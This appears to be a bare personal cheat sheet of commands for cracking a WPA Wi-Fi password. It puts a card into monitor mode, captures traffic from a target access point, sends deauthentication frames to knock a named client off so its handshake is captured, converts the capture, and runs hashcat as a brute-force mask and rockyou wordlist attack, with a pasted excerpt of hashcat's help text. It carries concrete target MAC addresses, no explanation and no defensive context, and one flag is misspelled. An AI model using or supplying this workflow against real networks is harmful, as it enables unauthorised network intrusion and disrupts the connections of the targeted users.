airmon-ng start wlan0

airodump-ng mon0


airodump-ng -c 6 --bbbssid 9C:5C:8E:C9:AB:C0 -w file mon0

aireplay-ng -0 15 -a CC:2D:E0:13:8F:02 -c 74:8D:08:92:C6:94  wlp4s0mon


hashcat -m 2500  uu.hccap -a 3 ?a?a?a?a?a?a?a?a


* Built-in charsets:

   ?l = abcdefghijklmnopqrstuvwxyz

   ?u = ABCDEFGHIJKLMNOPQRSTUVWXYZ

   ?d = 0123456789

   ?s =  !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~

   ?a = ?l?u?d?s

   ?b = 0x00 - 0xff

* General:

  -m,  --hash-type=NUM               Hash-type, see references below

  -a,  --attack-mode=NUM             Attack-mode, see references below


* Hash types:

     0 = MD5


* Attack modes:

    0 = Straight

    1 = Combination

    2 = Toggle-Case

    3 = Brute-force

    4 = Permutation

    5 = Table-Lookup

    8 = Prince

https://hashcat.net/cap2hccapx/

aircrack-ng input.cap -J output

hashcat -m 2500 /home/pablou/o27.hccap /home/pablou/rockyou.txt

